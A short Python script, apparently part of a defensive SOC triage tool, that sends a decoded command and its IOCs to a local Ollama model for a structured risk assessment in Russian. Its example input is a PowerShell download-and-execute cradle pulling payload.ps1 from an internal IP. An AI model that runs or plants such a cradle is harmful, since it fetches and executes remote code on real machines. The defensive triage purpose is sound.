import json
import urllib.error
import urllib.request
from typing import Dict


OLLAMA_URL = "http://localhost:11434/api/generate"
MODEL_NAME = "qwen2.5-coder:3b"


def analyze_command(decoded_cmd: str, iocs: Dict[str, list], timeout: int = 120) -> str:
    """Отправляет расшифрованную команду и IOC в локальную модель Ollama для SOC-триажа."""
    prompt = (
        "You are a concise Blue Team / SOC L1 triage assistant. "
        "Analyze this decoded command and extracted IOCs. "
        "Reply in Russian, strictly structured with 4 short lines:\n"
        "1. Risk (Low/Medium/High/Critical)\n"
        "2. Behavior (what it executes/downloads)\n"
        "3. MITRE ATT&CK (ID and name if applicable)\n"
        "4. Next step (concrete check for analyst)\n\n"
        f"Decoded command: {decoded_cmd}\n"
        f"IOCs: {json.dumps(iocs)}"
    )

    payload = {
        "model": MODEL_NAME,
        "prompt": prompt,
        "stream": False,
        "options": {
            "temperature": 0.1,
        },
    }

    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(
        OLLAMA_URL,
        data=json.dumps(payload).encode("utf-8"),
        headers={"Content-Type": "application/json"},
        method="POST",
    )

    try:
        with opener.open(req, timeout=timeout) as resp:
            body = json.loads(resp.read().decode("utf-8"))
            return body.get("response", "").strip()
    except (urllib.error.URLError, TimeoutError) as exc:
        return (
            f"[Ollama error: {exc}. "
            "Check 'ollama list' and ensure model is loaded.]"
        )


if __name__ == "__main__":
    sample_cmd = "IEX (New-Object Net.WebClient).DownloadString('http://192.168.1.50/payload.ps1')"
    sample_iocs = {"ips": ["192.168.1.50"], "urls": ["http://192.168.1.50/payload.ps1"]}
    print(analyze_command(sample_cmd, sample_iocs))
